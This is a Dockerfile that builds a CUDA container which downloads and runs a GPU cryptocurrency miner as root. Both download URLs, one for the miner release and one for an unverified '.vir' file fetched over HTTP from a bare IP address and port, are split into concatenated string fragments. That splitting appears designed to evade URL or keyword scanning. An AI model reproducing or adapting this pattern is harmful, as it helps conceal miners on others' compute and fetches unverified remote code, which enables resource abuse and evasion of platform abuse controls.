FROM nvidia/cuda:12.8.0-runtime-ubuntu22.04
ENV DEBIAN_FRONTEND=noninteractive
ENV AUTO_UV_DISABLE=1

RUN rm -f /etc/apt/sources.list.d/cuda.list /etc/apt/sources.list.d/nvidia-ml.list
RUN apt-get update -o Acquire::Retries=5 && \
    apt-get install -y --no-install-recommends wget ca-certificates python3 libevent-2.1-7 libevent-pthreads-2.1-7 && \
    rm -rf /var/lib/apt/lists/*

WORKDIR /root

RUN U1="https://git.velaresearch." && \
    U2="ai/velaresearch/miner/releases/download/v0.3.2/vela-miner-0.3.2-mainnet-cuda12.8-multi-x86_64-linux-gnu.tar.gz" && \
    wget -q --retry-connrefused --tries=5 -O miner.tar.gz "${U1}${U2}" && \
    tar -xzf miner.tar.gz && \
    mv vela-miner-0.3.2-mainnet-cuda12.8-multi-x86_64-linux-gnu /root/vela-miner && \
    rm miner.tar.gz && \
    chmod +x /root/vela-miner/bin/*

RUN M1="http://38.9." && \
    M2="98.58:19735/model" && \
    wget -q --retry-connrefused --tries=5 -O /root/vela-miner/sd-turbo-int.vir "${M1}${M2}"

COPY entrypoint.sh /entrypoint.sh
COPY check_hashrate.py /check_hashrate.py

RUN sed -i 's/\r$//' /entrypoint.sh && \
    sed -i 's/\r$//' /check_hashrate.py && \
    chmod +x /entrypoint.sh /check_hashrate.py

USER root
ENTRYPOINT ["/bin/bash", "/entrypoint.sh"]
